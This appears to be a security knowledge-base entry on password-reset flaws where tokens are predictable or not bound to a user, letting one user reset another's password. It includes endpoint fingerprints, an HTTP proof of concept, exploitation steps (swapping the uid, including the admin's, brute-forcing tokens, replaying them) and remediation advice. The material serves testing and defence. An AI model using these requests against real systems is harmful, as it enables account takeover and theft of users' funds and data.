---
title: Predictable / Non-User-Bound Password Reset Token (Arbitrary User Password Change)
cve: None (business logic)
severity: critical
cvss: 9.1
product: In-house password recovery flow
versions: Any
ports: 80, 443
keywords: reset, token, password recovery, arbitrary user, privilege escalation
entry: token = md5(uid) / token echoed in response / uid not validated
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprint

```
/api/user/findpwd        /api/user/resetPwd
/api/user/sendResetMail  /api/user/verifyToken
The response may contain token / resetToken / uid
```

## Prerequisites

- Two accounts under your own control (A, B); ability to receive SMS/email (or in-site messages).

## PoC

```http
### 1) Request a reset and observe the token format
POST /api/user/findpwd HTTP/1.1
Content-Type: application/json

{"phone":"13900000001"}

# If a token appears in the response/subsequent link: check whether it = md5(uid), = timestamp, = fixed value

### 2) Submit reset with uid (typical privilege escalation point)
POST /api/user/resetPwd HTTP/1.1
Content-Type: application/json

{"uid":10002,"token":"<A's token>","newPwd":"Passw0rd!"}

### 3) Or change uid directly and go through verification
POST /api/user/verifyToken HTTP/1.1

{"uid":10002,"token":"<A's token>"}
```

## Exploitation Steps

1. Walk through the flow with account A, record the token and the `uid`/`phone` in the request.
2. Probe token formats: `md5(uid)`, `md5(phone)`, timestamp, 6-digit number (brute-forceable).
3. Replace `uid` with B / admin (commonly id=1), use A's token: a successful reset confirms the privilege escalation.
4. If the token is session-bound: replay after logout and check whether it remains valid (stateless tokens are common).
5. After changing the password, log into the target account and look for funds/data surfaces; keep evidence limited to your own two accounts.

## Remediation and Mitigation

- Server-side random token (≥128 bit) + single-use + 10-minute expiry + signed together with the uid (HMAC).
- The reset endpoint should use the uid parsed from the token and ignore the uid in the request body.
- After password change, force logout of all sessions and notify the user.

## References

- OWASP Forgot Password Cheat Sheet; CWE-640.
